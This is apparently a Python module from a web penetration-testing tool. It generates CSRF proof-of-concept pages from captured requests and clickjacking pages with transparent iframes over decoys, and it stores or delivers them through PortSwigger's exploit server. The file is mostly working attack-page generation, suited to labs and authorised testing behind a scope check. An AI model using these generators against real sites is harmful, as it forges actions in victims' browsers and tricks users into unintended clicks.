"""Proof-of-concept generators: CSRF PoC, clickjacking page, exploit-server upload.

The CSRF generator turns a request from History into an HTML page that makes the
victim's browser send the same request (cross-site form, or a top-level
navigation for GET). The clickjacking generator frames a target page under a
transparent iframe with "click me" decoys. Both pages are plain HTML meant for
an exploit server (PortSwigger's, or any static host); ``send_to_exploit_server``
stores one there with a single request.
"""
from __future__ import annotations

import html
import json
import re
import sqlite3
import time
from typing import Optional
from urllib.parse import parse_qsl, unquote_to_bytes, urlencode, urlsplit, urlunsplit

import httpx

from blackwall.htmlread import unescape

DEFAULT_HEAD = "HTTP/1.1 200 OK\nContent-Type: text/html; charset=utf-8"
ENCODINGS = ("auto", "urlencoded", "multipart", "text/plain")
DELIVERIES = ("form", "navigate")
REFERRERS = ("", "no-referrer", "unsafe-url")


def _attr(s: str) -> str:
    return html.escape(s, quote=True)


def _js(s: str) -> str:
    """A JS string literal that is also safe inside a <script> element."""
    return json.dumps(s).replace("<", "\\u003c").replace(">", "\\u003e")


def _header(headers: list, name: str) -> str:
    return next((v for k, v in headers if k.lower() == name), "")


_NOT_UTF8 = "bytes that are not valid UTF-8 were replaced by U+FFFD: this page cannot send them unchanged"


def _lossy(data: "bytes | str") -> bool:
    """Does the percent-decoded text hold bytes that are not UTF-8 (the page is UTF-8 and cannot send them)?"""
    raw = data.encode("utf-8", "surrogatepass") if isinstance(data, str) else data
    try:
        unquote_to_bytes(raw).decode("utf-8")
    except UnicodeDecodeError:
        return True
    return False


def parse_request(method: str, url: str, headers: list, body: Optional[bytes]) -> dict:
    """What a cross-site page needs: method, action URL, fields and how they are encoded.

    ``fields`` is a list of [name, value]. ``encoding`` is the closest form
    encoding to the original body; ``json_body`` keeps a JSON body as text,
    because a form can only fake it with the text/plain trick.
    """
    parts = urlsplit(url)
    ctype = _header(headers, "content-type").lower()
    body = body or b""
    out = {"method": method.upper(), "url": url, "fields": [], "encoding": "urlencoded",
           "json_body": None, "notes": []}
    if out["method"] == "GET" or not body:
        out["fields"] = [list(p) for p in parse_qsl(parts.query, keep_blank_values=True)]
        out["url"] = urlunsplit(parts._replace(query=""))
        out["query_fields"] = True
        if out["method"] != "GET":
            out["notes"].append("empty body: the query string is sent as form fields")
        if _lossy(parts.query):
            out["notes"].append(_NOT_UTF8)
        return out
    if "multipart/form-data" in ctype:
        out["fields"], skipped = _multipart_fields(_header(headers, "content-type"), body)
        out["notes"] += [f"file field '{n}' left out: a form cannot attach a file cross-site" for n in skipped]
        out["encoding"] = "multipart"
        if any("\ufffd" in n + v for n, v in out["fields"]) and "\ufffd".encode() not in body:
            out["notes"].append(_NOT_UTF8)
        return out
    text = body.decode("utf-8", "replace")
    # a declared type wins (XML holds "=" too); without one the text decides
    form = "x-www-form-urlencoded" in ctype or (
        not ctype and "=" in text and "\n" not in text.strip() and not text.lstrip().startswith("<"))
    if (_lossy(body) if form else "\ufffd" in text and "\ufffd".encode() not in body):
        out["notes"].append(_NOT_UTF8)
    if "json" in ctype or text.lstrip()[:1] in ("{", "["):
        out["json_body"] = text
        out["encoding"] = "text/plain"
        out["notes"].append("JSON body: sent as text/plain (works only if the server ignores Content-Type)")
        return out
    if form:
        out["fields"] = [list(p) for p in parse_qsl(text, keep_blank_values=True)]
        return out
    out["encoding"] = "text/plain"
    name, sep, value = text.partition("=")
    out["fields"] = [[name, value]] if sep else [[text, ""]]
    out["notes"].append("unknown body type: sent as text/plain, byte-exact only up to the form's own '='")
    return out


def _multipart_fields(content_type: str, body: bytes) -> tuple[list[list[str]], list[str]]:
    """Text fields of a multipart body, in order; names of file fields are returned apart."""
    m = re.search(r'boundary="?([^";]+)"?', content_type, re.I)
    if not m:
        return [], []
    fields, files = [], []
    for part in body.split(b"--" + m.group(1).encode("latin-1"))[1:]:
        if part.startswith(b"--"):
            break
        head, sep, value = part.lstrip(b"\r\n").partition(b"\r\n\r\n")
        if not sep:
            continue
        disp = next((l for l in head.decode("latin-1").split("\r\n")
                     if l.lower().startswith("content-disposition:")), "")
        name = re.search(r'\bname="([^"]*)"', disp)
        if not name:
            continue
        if re.search(r'\bfilename=', disp):
            files.append(name.group(1))
            continue
        value = value[:-2] if value.endswith(b"\r\n") else value
        fields.append([name.group(1), value.decode("utf-8", "replace")])
    return fields, files


def _json_trick(body: str) -> list[list[str]]:
    """Split a JSON object so a text/plain form sends ``name=value`` as valid JSON.

    ``{"a":1}`` becomes name ``{"a":1,"x":"`` and value ``"}`` → ``{"a":1,"x":"="}``.
    """
    s = body.strip()
    if s.endswith("}") and s.startswith("{"):
        inner = s[:-1].rstrip()
        sep = "," if inner.rstrip() != "{" else ""
        return [[inner + sep + '"bw":"', '"}']]
    name, sep, value = s.partition("=")    # not an object: best effort, the '=' lands where it falls
    return [[name, value]] if sep else [[s, ""]]


def _action_query(req: dict, query: str) -> str:
    """The query of the target URL without the pairs that are already form fields: a GET request's full URL may be typed
    as the target, and the fields (also a changed or deleted one) are what the user wants sent."""
    own = {tuple(f) for f in req["fields"]} if req.get("query_fields") else set()
    return "&".join(p for p in query.split("&") if own.isdisjoint(parse_qsl(p, keep_blank_values=True)))


def csrf_poc(req: dict, *, fields: Optional[list] = None, method: str = "auto",
             encoding: str = "auto", delivery: str = "form", auto_submit: bool = True,
             action: str = "", prestep_url: str = "", referrer: str = "",
             referrer_query: str = "") -> dict:
    """Build the CSRF PoC page from ``parse_request`` output and the user's options.

    ``fields`` overrides the parsed fields (the user may drop the token or change
    a value). ``prestep_url`` is loaded first as an image (e.g. a header
    injection that sets a cookie); the form is sent when it finishes.
    ``referrer``: "no-referrer" drops the Referer header, "unsafe-url" sends the
    full URL; ``referrer_query`` is put in the PoC's own query string with
    history.pushState so the Referer contains it (e.g. the target's host).
    """
    if encoding not in ENCODINGS or delivery not in DELIVERIES or referrer not in REFERRERS:
        raise ValueError("unknown encoding, delivery or referrer option")
    m = (req["method"] if method == "auto" else method).upper()
    if m not in ("GET", "POST"):
        raise ValueError("a cross-site form can only send GET or POST")
    enc = req["encoding"] if encoding == "auto" else encoding
    if fields is None:
        fields = _json_trick(req["json_body"]) if req.get("json_body") is not None else req["fields"]
    fields = [[str(n), str(v)] for n, v in fields]
    target = action.strip() or req["url"]
    notes = list(req.get("notes", []))
    head = DEFAULT_HEAD + ("\nReferrer-Policy: unsafe-url" if referrer == "unsafe-url" else "")

    lines = ["<!DOCTYPE html>", "<html>", "<head>"]
    if referrer == "no-referrer":
        lines.append('<meta name="referrer" content="no-referrer">')
    lines += ["</head>", "<body>"]
    script: list[str] = []
    if referrer_query:
        script.append(f"history.pushState('', '', '?' + {_js(referrer_query)});")
    if delivery == "navigate":
        if m != "GET":
            notes.append("top-level navigation is always GET: method set to GET")
            m = "GET"
        u = urlsplit(target)
        q = "&".join(x for x in (_action_query(req, u.query), urlencode([tuple(f) for f in fields])) if x)
        nav = urlunsplit(u._replace(query=q))
        go = f"document.location = {_js(nav)};"
        lines.append(f'<a id="bw-go" href="{_attr(nav)}">click</a>')
    else:
        enctype = {"multipart": "multipart/form-data", "text/plain": "text/plain"}.get(enc)
        query = urlsplit(target).query if m == "GET" else ""
        if query:             # the browser replaces the query of a GET form's action with the fields: it goes in as fields
            target = urlunsplit(urlsplit(target)._replace(query=""))
            query = _action_query(req, query)
            if _lossy(query) and _NOT_UTF8 not in notes:
                notes.append(_NOT_UTF8)
        attrs = f'id="bw-form" action="{_attr(target)}" method="{m}"'
        if enctype and m == "POST":
            attrs += f' enctype="{enctype}"'
        lines.append(f"<form {attrs}>")
        # not in the returned "fields": the user edits those and sends them back, which would add the query twice
        for n, v in [*parse_qsl(query, keep_blank_values=True), *fields]:
            lines.append(f'  <input type="hidden" name="{_attr(n)}" value="{_attr(v)}">')
        lines.append('  <input type="submit" value="Submit request">')
        lines.append("</form>")
        go = "HTMLFormElement.prototype.submit.call(document.getElementById('bw-form'));"    # a field may be named "submit"
        if m == "GET" and enc != "urlencoded":
            notes.append("GET forms ignore enctype: fields go in the query string")
    if prestep_url:
        lines.append(f'<img src="{_attr(prestep_url)}" style="display:none" '
                     f'onerror="bwGo()" onload="bwGo()">')
        script.append("var bwSent = false;")
        script.append("function bwGo() { if (bwSent) return; bwSent = true; " + go + " }")
        if not auto_submit:
            notes.append("a pre-step always sends the request when it finishes")
    elif auto_submit:
        script.append(go)
    if script:
        lines += ["<script>", *script, "</script>"]
    lines += ["</body>", "</html>"]
    return {"html": "\n".join(lines) + "\n", "head": head, "method": m, "encoding": enc,
            "fields": fields, "notes": notes}


def clickjacking_poc(url: str, *, decoys: list, width: int = 1000, height: int = 700,
                     opacity: float = 0.1, sandbox: bool = False) -> dict:
    """A transparent iframe over "click" decoys; one decoy per step for multistep.

    ``decoys`` is a list of {"text", "top", "left"} (pixels, inside the frame: the page has no
    margin, so a button at (x, y) in the framed page is covered by a decoy at top=y, left=x).
    ``sandbox`` adds sandbox="allow-forms" so a frame buster script cannot run.
    Start with opacity 0.1 to line the decoys up, then send it with ~0.0001.
    """
    if not url.startswith(("http://", "https://")):
        raise ValueError("the framed page must be an http(s) URL")
    if not decoys:
        raise ValueError("at least one decoy")
    width, height = max(100, min(int(width), 4000)), max(100, min(int(height), 4000))
    opacity = max(0.0, min(float(opacity), 1.0))
    css = [
        f"  iframe {{ position: relative; width: {width}px; height: {height}px; "
        f"opacity: {opacity:g}; z-index: 2; border: 0; }}",
        "  body { margin: 0; }",
        "  .bw-decoy { position: absolute; z-index: 1; }",
    ]
    lines = ["<!DOCTYPE html>", "<html>", "<head>", "<style>", *css, "</style>", "</head>", "<body>"]
    for d in decoys:
        top, left = int(d.get("top", 0)), int(d.get("left", 0))
        lines.append(f'<div class="bw-decoy" style="top: {top}px; left: {left}px;">'
                     f"{html.escape(str(d.get('text') or 'Click me'))}</div>")
    sb = ' sandbox="allow-forms"' if sandbox else ""
    lines.append(f'<iframe src="{_attr(url)}"{sb}></iframe>')
    lines += ["</body>", "</html>"]
    return {"html": "\n".join(lines) + "\n", "head": DEFAULT_HEAD}


# -- exploit server ----------------------------------------------------------
ACTIONS = ("STORE", "VIEW_EXPLOIT", "DELIVER_TO_VICTIM", "ACCESS_LOG")


def exploit_form(path: str, head: str, body: str, action: str, https: bool) -> bytes:
    """The form PortSwigger's exploit server expects on POST /."""
    fields = [("responseFile", path), ("responseHead", head.replace("\r\n", "\n")),
              ("responseBody", body), ("formAction", action)]
    if https:
        fields.insert(0, ("urlIsHttps", "on"))
    return urlencode(fields).encode()


_ACTION_PATH = {"DELIVER_TO_VICTIM": "/deliver-to-victim", "ACCESS_LOG": "/log"}
_LOG_LINE = re.compile(r'^(?P<ip>\S+)\s+(?P<time>\d{4}-\d\d-\d\d \d\d:\d\d:\d\d(?: [+-]\d{4})?)?\s*"(?P<request>[^"]*)"\s+(?P<status>\d{3})(?:\s+"(?P<ua>.*)")?')


def parse_access_log(page: str) -> tuple[str, list[dict]]:
    """The exploit server's log page: the text of its <pre> block and one dict per line."""
    pres = re.findall(r"<pre[^>]*>(.*?)</pre>", page, re.S | re.I)
    text = unescape("\n".join(re.sub(r"<[^>]+>", "", p) for p in pres)) if pres else \
        unescape(re.sub(r"<[^>]+>", "", page)).strip()
    rows = []
    for ln in text.splitlines():
        if not ln.strip():
            continue
        m = _LOG_LINE.match(ln.strip())
        rows.append({"line": ln, **({k: v for k, v in m.groupdict().items() if v} if m else {})})
    return text, rows


def _get(client, session, url, verify_tls):
    resp, req, _raw, _notes = session.send_sync(
        client, tool="exploit", method="GET", url=str(url), headers=[], body=None,
        follow_redirects=False, verify_tls=verify_tls)
    return resp, req


def send_to_exploit_server(server: str, *, html_body: str, head: str = DEFAULT_HEAD,
                           path: str = "/exploit", action: str = "STORE",
                           verify_tls: bool = False, timeout: float = 20.0) -> dict:
    """Store (or deliver) the page on the exploit server; the request lands in History."""
    from blackwall import config, db, project, session, target

    if action not in ACTIONS:
        raise ValueError(f"unknown action: {action}")
    u = httpx.URL(server.strip())
    if u.scheme not in ("http", "https") or not u.host:
        raise ValueError("exploit server must be an http(s) URL")
    if not path.startswith("/"):
        path = "/" + path
    if action in ("STORE", "DELIVER_TO_VICTIM") and not html_body.strip():
        raise ValueError(f"{action} needs a non-empty html body")
    base = str(u.copy_with(path="/", query=None, fragment=None))
    body = exploit_form(path, head, html_body, action, u.scheme == "https")
    hdrs = [("Content-Type", "application/x-www-form-urlencoded")]
    conn = db.connect()
    flow_ids: list[int] = []
    unsaved: dict = {}
    location = None
    error = None

    def keep(req: httpx.Request, resp: httpx.Response, started: float) -> None:
        try:
            with project.storing(conn) as same:
                fid = target._store(conn, "exploit", req, resp, started)
        except sqlite3.Error as exc:        # the server has the request: the action goes on and is told as done
            unsaved["not_stored"] = str(exc)
            return
        if same:
            flow_ids.append(fid)
    try:
        with httpx.Client(verify=verify_tls, timeout=timeout,
                          event_hooks={"request": [lambda r: config.enforce_scope(r.url.host)]}) as client:
            need = _ACTION_PATH.get(action)
            if action == "ACCESS_LOG" or (action == "VIEW_EXPLOIT" and not html_body.strip()):
                # Read the log / the stored page directly: the form POST always carries a body, so
                # one with an empty body would overwrite the stored exploit.
                view = need if action == "ACCESS_LOG" else path
                resp, req = _get(client, session, httpx.URL(base).copy_with(path=view), verify_tls)
                keep(req, resp, time.time())
            else:
                started = time.time()
                resp, req, _raw, _notes = session.send_sync(
                    client, tool="exploit", method="POST", url=base, headers=hdrs, body=body,
                    follow_redirects=False, verify_tls=verify_tls)
                keep(req, resp, started)
                location = resp.headers.get("location")
                post_ok = resp.status_code < 400
                # PortSwigger's server answers "deliver" / "view" with a 302 and does the
                # work on the GET it points at (/deliver-to-victim). Follow up to three hops
                # on the same host (the scheme/port of the address the user gave is kept: the
                # lab's proxy may emit http:// Locations), then make sure the action's own
                # endpoint was really requested, so one call always completes the action.
                hit = False
                hops = 0
                while action != "STORE" and resp.is_redirect and resp.headers.get("location") and hops < 3 \
                        and not project.changed():
                    try:
                        nxt = httpx.URL(base).join(resp.headers["location"])
                    except (httpx.InvalidURL, ValueError):      # nothing to follow; the action's own GET is below
                        break
                    if nxt.host != u.host:
                        break
                    nxt = httpx.URL(base).copy_with(path=nxt.path, query=nxt.query or None)
                    resp, req = _get(client, session, nxt, verify_tls)
                    keep(req, resp, time.time())
                    hit = hit or (need is not None and nxt.path == need)
                    hops += 1
                if need and not hit:
                    if project.changed():
                        error = f"another project was opened meanwhile; {need} was not requested"
                    elif post_ok:
                        nxt = httpx.URL(base).copy_with(path=need)
                        resp, req = _get(client, session, nxt, verify_tls)
                        keep(req, resp, time.time())
                    else:
                        error = f"exploit server rejected the POST (HTTP {resp.status_code}); {need} was not requested"
    finally:
        conn.close()
    ok = resp.status_code < 400
    out = {"ok": ok, "status": resp.status_code, "flow_id": flow_ids[-1] if flow_ids else None, "flow_ids": flow_ids,
           "exploit_url": base.rstrip("/") + path, "action": action, "location": location, **unsaved}
    if project.changed():               # their ids would name other requests now
        out |= {"flow_id": None, "flow_ids": [], "project_changed": True}
    if error:
        out["error"] = error
    if action == "DELIVER_TO_VICTIM":
        out["delivered"] = ok and not error
    if action == "ACCESS_LOG":
        out["log_text"], out["log"] = parse_access_log(resp.text if resp.content else "")
    return out
